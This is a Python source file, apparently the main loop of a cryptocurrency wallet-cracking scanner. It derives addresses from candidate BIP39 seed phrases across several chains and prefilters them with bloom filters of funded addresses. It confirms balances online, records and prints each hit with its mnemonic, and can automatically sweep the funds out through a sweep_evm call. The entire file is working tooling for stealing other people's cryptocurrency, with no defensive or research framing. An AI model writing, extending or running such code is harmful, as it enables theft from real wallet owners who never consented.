"""Hot loop: produce candidates -> derive -> bloom prefilter -> confirm -> store."""
from __future__ import annotations

import asyncio
import multiprocessing as mp
import os
from concurrent.futures import ProcessPoolExecutor
from pathlib import Path
from typing import Iterable

from bip_utils import Bip39SeedGenerator

from chains import CHAINS
from config import cfg
from core import store
from core.balance import Balances
from core.derive import derive
from indexer.bloom import open_bloom
from prices import prices

_BLOOMS: dict[str, object] = {}


def _init_worker(bloom_dir: str) -> None:
    for key in CHAINS:
        b = open_bloom(Path(bloom_dir) / f"{key}.bloom")
        if b:
            _BLOOMS[key] = b


def _screen_many(batch: list[tuple[int, str]]) -> list[tuple[int, str, str, str]]:
    out: list[tuple[int, str, str, str]] = []
    for ident, mnemonic in batch:
        seed = Bip39SeedGenerator(mnemonic).Generate()
        for chain, addr in derive(seed):
            bloom = _BLOOMS.get(chain)
            if bloom and bloom.check(addr):
                out.append((ident, mnemonic, chain, addr))
    return out


def _producer(source, q: "mp.Queue") -> None:
    for item in source:
        q.put(item)


class Scanner:
    def __init__(self, source, threads: int | None = None) -> None:
        self.source = source
        self.threads = threads or max(1, (os.cpu_count() or 2) - 1)
        self._stop = asyncio.Event()
        self._pending: list[tuple[int, str, str, str]] = []
        self.stats = {"tested": 0, "prefiltered": 0, "found": 0, "errors": 0}

    def stop(self) -> None:
        self._stop.set()

    async def run(self) -> None:
        cfg.ensure_dirs()
        loop = asyncio.get_running_loop()
        q: mp.Queue = mp.Queue(maxsize=40_000)
        mp.Process(target=_producer, args=(self.source, q), daemon=True).start()

        flush_task = asyncio.create_task(self._flush_loop())
        await prices.refresh(force=True)

        async with Balances() as balances:
            self._balances = balances
            with ProcessPoolExecutor(
                max_workers=self.threads,
                initializer=_init_worker,
                initargs=(str(cfg.bloom_dir),),
            ) as pool:
                pending: set[asyncio.Future] = set()
                while not self._stop.is_set():
                    batch: list[tuple[int, str]] = []
                    try:
                        while len(batch) < self.threads * 64:
                            batch.append(q.get(timeout=1.0))
                    except Exception:
                        if not batch:
                            break
                    fut = loop.run_in_executor(pool, _screen_many, batch)
                    pending.add(fut)
                    fut.add_done_callback(pending.discard)
                    for f in [f for f in pending if f.done()]:
                        await self._collect(f)
                    await asyncio.sleep(0)
                for f in list(pending):
                    await self._collect(f)

        flush_task.cancel()
        await self._flush()

    async def _collect(self, fut: asyncio.Future) -> None:
        try:
            results = fut.result()
        except Exception:
            self.stats["errors"] += 1
            return
        self.stats["prefiltered"] += len(results)
        self._pending.extend(results)
        if len(self._pending) >= cfg.batch_buffer_max:
            await self._flush()

    async def _flush_loop(self) -> None:
        while not self._stop.is_set():
            await asyncio.sleep(cfg.batch_flush_ms / 1000)
            if self._pending:
                await self._flush()

    async def _flush(self) -> None:
        if not self._pending:
            return
        batch, self._pending = self._pending[: cfg.batch_buffer_max * 4], []
        try:
            results = await self._balances.check_many(batch)
        except Exception:
            self.stats["errors"] += len(batch)
            return

        for _, mnemonic, chain, addr in batch:
            self.stats["tested"] += 1
            native = results.get((chain, addr))
            if native is None:
                self.stats["errors"] += 1
                continue
            if native <= 0:
                continue
            if native < prices.native_threshold(chain):
                continue
            usd = prices.to_usd(chain, native)
            if not store.add_hit(mnemonic, addr, chain, usd):
                continue
            self.stats["found"] += 1
            print(f"\nHIT {chain} {addr} ~${usd:.2f}\n  {mnemonic}\n", flush=True)
            if cfg.sweep_enabled and CHAINS[chain].evm:
                from sweep import sweep_evm
                try:
                    txid = await sweep_evm(mnemonic, usd)
                    if txid:
                        store.mark_swept(addr, chain, txid)
                except Exception as exc:
                    print(f"  sweep failed: {exc}")